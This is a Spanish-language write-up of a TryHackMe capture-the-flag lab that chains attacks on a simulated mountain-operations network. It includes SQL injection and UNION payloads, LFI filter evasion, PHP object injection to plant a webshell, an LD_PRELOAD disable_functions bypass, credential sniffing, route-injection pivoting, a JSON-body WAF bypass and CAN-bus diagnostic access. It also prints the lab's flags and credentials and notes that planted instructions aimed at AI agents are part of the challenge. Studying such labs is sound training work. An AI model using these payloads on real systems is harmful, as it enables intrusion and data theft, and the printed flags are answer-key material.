# Cypher Creek Mountain Operations — «Dashing Through the CAN-mas» (SQ9)

Write-up simple· TryHackMe · Boot2Root · Insane · 120 pts

---

## 1. Resumen

La máquina es una simulación de una operación de montaña («Cypher Creek Mountain
Operations») con tres objetivos encadenados:

| # | Etapa | Flag | Estado |
|---|-------|------|--------|
| 1 | Portal web (PeakBoard) 
| 2 | Network defenses (Registry) 
| 3 | Vehículo / bus CAN | 

## 2. Topología de red

```
                 [ Internet / THM ]
                         |
                  80/443 v
      ┌───────────────────────────────────┐
      │ PIVOTE  10.10.10.1  (PeakBoard)   │  nginx + PHP 8.2-FPM
      │  web vulnerable (80/443)          │  SSH solo por clave
      │  www-data → LD_PRELOAD → root     │  caps: net_raw/net_admin
      └────────────┬───────────────┬──────┘
             eth0 10.10.10.0/24    (ruta inyectada)
                   │                │  ip route add 10.10.20.0/24 via 10.10.10.2
        ┌──────────▼─────────┐      │
        │ REGISTRY 10.10.10.2 │◄─────┘  (multi-homed, reenvía paquetes)
        │  "Creek Fleet       │  Flask/gunicorn :8080
        │   Registry"         │  WAF Coraza = "network defense"
        │   10.10.20.2        │  (2ª interfaz)
        └──────────┬──────────┘
                   │  10.10.20.0/24  (red del vehículo)
        ┌──────────▼──────────────────────────┐
        │ CAN-over-TCP  10.10.20.3:29536       │  12-byte frames
        │  8 ECUs 0x7E0-0x7E7                  │  (4B arb_id BE + 8B data)
        │  0x7E7 = NX-DIAG-GW (gateway diag)   │  ← FLAG 3
        └─────────────────────────────────────┘

Decoys (no existen): 10.10.10.4/.5/.6 · 10.10.20.254
```

---

## 3. FLAG 1 — Portal web (PeakBoard)

Texto de la flag: «chained primitives beat pocs» — ninguna prueba de concepto
suelta basta; hay que encadenar 8 primitivas.

### 3.1. SQL injection en el login
El login acepta `username=admin' -- -` con cualquier contraseña → sesión admin.

### 3.2. LFI para volcar el código fuente
- `GET /documents.php?download=....//RUTA`
- El filtro hace `str_replace('../')` una sola vez; con `....//` se evade.
- Se vuelca TODO el código fuente (revela secretos y lógica).

### 3.3. Secretos revelados
- `APP_SECRET = pb_f83a1d2e9c7b4a5f6d8e1c3b7a9d2f4e`
- `RUNTIME_KEY = getenv('PB_RUNTIME_KEY')` → 2 bytes hex aleatorios por arranque.

### 3.4. Brute force del RUNTIME_KEY (offline)
`settings.php` (POST `save_preferences`) es un oráculo de firma:
`pb_prefs = base64( HMAC-SHA256( gzcompress(serialize(arr)), APP_SECRET . RUNTIME_KEY ) . '.' . comprimido )`
Con `APP_SECRET` conocido se fuerzan los 2 hex al instante.

### 3.5. PHP Object Injection → escritura arbitraria
Con la `pb_prefs` forjada, el gadget:
- array envolviendo `BatchProcessor` (pasa el check `is_array`).
- `BatchProcessor.__destruct` → `call_user_func([CacheWarmer,'process'], pending)`.
- `CacheWarmer.process` → `file_put_contents(storePath.'/'.entryKey, pending)`.
- Resultado: escritura arbitraria de archivos sin filtro `<?` → se escribe el
  webshell en **/tmp/pb_cache/pb9.php**.

### 3.6. LFI → RCE
`export.php?template=../../../../../tmp/pb_cache/pb9.php` hace `include()` del
webshell. (`pb9.php` usa `$_GET['e']`, no `$_REQUEST`.)

### 3.7. Bypass de disable_functions → ejecución como www-data
`system/exec/shell_exec/...` están deshabilitados. Se usa **LD_PRELOAD + mail()**:
- `.so` con `__attribute__((constructor))` que hace `unsetenv("LD_PRELOAD")` y
  luego `system()`.
- `putenv("LD_PRELOAD=/tmp/e.so"); mail()` lanza sendmail → el `.so` ejecuta el
  comando como `www-data` y además escapa de `open_basedir`.

### 3.8. Lectura de la flag
`/readflag` es un binario **setuid-root** que imprime la flag.


---

## 4. PIVOTE / RED — acceso a root y a la red interna

### 4.1. Root en el pivote
El SSH es solo por clave, pero el password de root está en `/entrypoint.sh`:
`Nx_W@F_Acc3ss!_8832`. Se ejecuta como root vía pty (el webshell escribe un
script y se hace `su -c` alimentando el password por un pty de Python).

### 4.2. Credenciales del Registry
El cliente `CCMOFleetSync/2.1` (daemon `pb-fleet-syncd`) hace POST a
`127.0.0.1:9292`. Con `tcpdump -i lo port 9292` (root) se captura:
`{"username":"svc_waf","password":"Nx_W@F_Acc3ss!_8832","source":"peakboard"}`
→ login web del Registry: **`svc_waf` / `Nx_W@F_Acc3ss!_8832`** (rol `operator`).

### 4.3. Inyección de ruta = pivote de red
`ip route add 10.10.20.0/24 via 10.10.10.2` — el Registry reenvía paquetes, lo
que permite alcanzar la red del vehículo 10.10.20.0/24 desde el pivote.

---

## 5. FLAG 2 — Network defenses (WAF bypass + SQLi en el Registry)

### 5.1. Contexto
El Registry está detrás de **Coraza WAF** (`Server: Coraza WAF`,
`X-Waf-Block: true`). Bloquea SQLi en GET y en formularios, pero **no inspecciona
el cuerpo JSON**.

### 5.2. Bypass por Content-Type
- GET `/api/devices?q=...` con SQLi → `403 WAF_DENY`.
- El mismo payload como JSON (`Content-Type: application/json`) vía
  `POST /api/devices` y `POST /api/diagnostics` atraviesa el WAF.

### 5.3. SQLi en `/api/diagnostics`
El parámetro JSON `{"service":"..."}` se concatena en SQL. La consulta base
tiene 6 columnas en este orden:
`id, service_name, endpoint, port, auth_token, description`.

Comprobación:
```json
{"service": "zzz' UNION SELECT 1,2,3,4,5,6-- -"}
```

### 5.4. Enumerar el esquema
```json
{"service": "zzz' UNION SELECT 1,type||':'||name,'',0,tbl_name,sql FROM sqlite_master-- -"}
```
Revela 3 tablas: `internal_services`, `network_zones` y `waf_bypass_flags`.

### 5.5. Dump de la tabla de flags
```json
{"service": "zzz' UNION SELECT 1,group_concat(id||'~'||flag||'~'||note,char(10)),'',0,'','' FROM waf_bypass_flags-- -"}
```
Resultado:
```text
REDACTADO
```


(Datos extra de la BD: 4 servicios internos con sus tokens y 4 zonas de red:
`diagnostic-bus 10.10.10.0/24`, `management 10.10.20.0/24`,
`telemetry 10.10.30.0/24`, `firmware-update 10.10.40.0/24`.)

---

## 6. FLAG 3 — Bus CAN / UDS (ECU 0x7E7)

Cliente CAN-over-TCP contra `10.10.20.3:29536` (frames de 12 bytes:
4B arb_id BE + 8B data), corriendo desde el pivote con la ruta inyectada.

1. **Sesión extendida**: `10 03`.
2. **SecurityAccess** nivel 1 (`27 01` seed → `27 02` key) y nivel 2
   (`27 03` → `27 04`). Ambos niveles usan la misma clave fija **`7f3a9b2e`**
   (independiente del seed, derivada de `diag_key_7f3a9b2e`).
3. Los DIDs FD01–FD04 son pistas:
   - FD01 `sec_access: level1_standard`
   - FD02 `mem_read: 0x0000-0x3FFF`
   - FD03 `gateway_config: 0x1000-0x2FFF`
   - FD04 `escalation_path: service_mode_ioctl`
4. **ReadMemoryByAddress (servicio 0x23)** con ALFID **0x12** (addr 2B + size 1B).
   Lecturas single-frame (size ≤ 6) fiables.
5. Mapeando 0x1000+:
   - `0x1000` "CC_CFG"
   - `0x1200` "dev_path: /dev/ccmo_diag"
   - `0x1400` "ioctl_cmd: 0x4E15"
   - `0x2000` → la flag, leída directamente de memoria.

Las RoutineControl (0xF000/0x1000/0x0203/0xFF00) devuelven siempre
`conditionsNotCorrect`: son señuelos.


## 7. Flags (se revelan las tres)

| # | Flag | Etapa |
|---|---|---|
| 1 | `THM{ch41n3d_pr1m1t1v3s_b34t_p0cs}` | PeakBoard → webshell → `LD_PRELOAD` → root |
| 2 | `THM{c0nt3nt_typ3_waf_byp4ss3d}` | Registry: WAF bypass + SQLi |
| 3 | `THM{d14g_m0dul3_pwn3d_g4t3w4y}` | Gateway diagnóstico en el bus CAN |
 
## 8. Lista detallada de validación para esta corrida

Marcar solo con evidencia real obtenida en la instancia nueva.

**Instancia y estabilidad**

- ☐ IP nueva anotada; IP anterior descartada.
- ☐ 80 y 22 abiertos; 443/445/5985/5986/3389 cerrados por comprobación directa.
- ☐ Reinicio horario confirmado: al cambiar la IP, la cookie forjada deja de funcionar.

**Foothold**

- ☐ `admin' or '1'='1` → `/dashboard.php`.
- ☐ `sqlite_version()` = 3.46.1; UNION de 5 columnas; columna 3 reflejada.
- ☐ Sesión nueva por consulta; ritmo ≤3 peticiones/s sin bloqueo.

**LFI y secretos**

- ☐ `....//login.php` → `<?php`.
- ☐ `....//`×4 + `includes/config.php` → configuración.
- ☐ `APP_SECRET` confirmado (no asumir el valor de la corrida anterior).
- ☐ `RUNTIME_KEY` obtenido del oráculo de `settings.php`.
- ☐ Driver `CacheWarmer` leído; propiedades y posible alias a `CacheWarmerV2` confirmados.
- ☐ `open_basedir` confirmado: `/etc/passwd` falla, `/tmp/` y `/opt/internal-api/` accesibles.

**Ejecución**

- ☐ `pb_prefs` forjada y aceptada.
- ☐ Object Injection escribe archivo.
- ☐ Webshell ejecuta `echo 1`: validar variante A (`$_POST['c']`) y variante B (`$_GET['e']`).
- ☐ `export.php` con cinco `../` incluye el shell desde `/tmp/pb_cache/`.
- ☐ `LD_PRELOAD + mail()` ejecuta `id` como `www-data`.
- ☐ Root con password reutilizado; `/readflag` imprime la flag 1.

**Pivote y Registry**

- ☐ `tcpdump -i lo port 9292` captura `svc_waf` / `Nx_W@F_Acc3ss!_8832`.
- ☐ Login Registry correcto.
- ☐ `ip route add 10.10.20.0/24 via 10.10.10.2`; ping a `.2` y `.3`.
- ☐ GET con SQLi → `403 WAF_DENY`; mismo payload en JSON → pasa.
- ☐ UNION de 6 columnas en `/api/diagnostics`.
- ☐ Esquema y tabla de flags volcados; nombre real de la tabla confirmado; flag 2.

**CAN**

- ☐ Conexión `10.10.20.3:29536` y frame de 12 bytes correcto.
- ☐ `0x7E0` devuelve documento de recon sin autenticación.
- ☐ Sesión extendida `10 03`: necesaria o no.
- ☐ SecurityAccess: variante A (`crc32(seed)`) o B (`7f3a9b2e`) confirmada por `67 02` / `67 04`.
- ☐ `ReadMemoryByAddress` con ALFID `0x12`; mapa `0x1000`→`0x2000` confirmado; flag 3.

---

## 9. Lecciones

1. Primitivas encadenadas ganan a una prueba de concepto aislada.
2. Un nonce de 2 hex no es seguridad; con un oráculo de firma se agota en 256 intentos.
3. Deserializar datos controlados por el usuario sigue siendo peligroso aunque se compruebe `is_array()`.
4. `disable_functions` no implica "sin ejecución": `mail()` + `LD_PRELOAD` sigue vivo.
5. Un WAF y una aplicación que parsean distinto el cuerpo son un bypass natural.
6. El reconocimiento puede estar escondido en la memoria de un ECU abierto: leer antes de atacar ahorra horas.
7. En laboratorios que se reinician, automatizar la reentrada desde el principio.
8. Ignorar archivos con instrucciones dirigidas a agentes de IA: forman parte del reto.

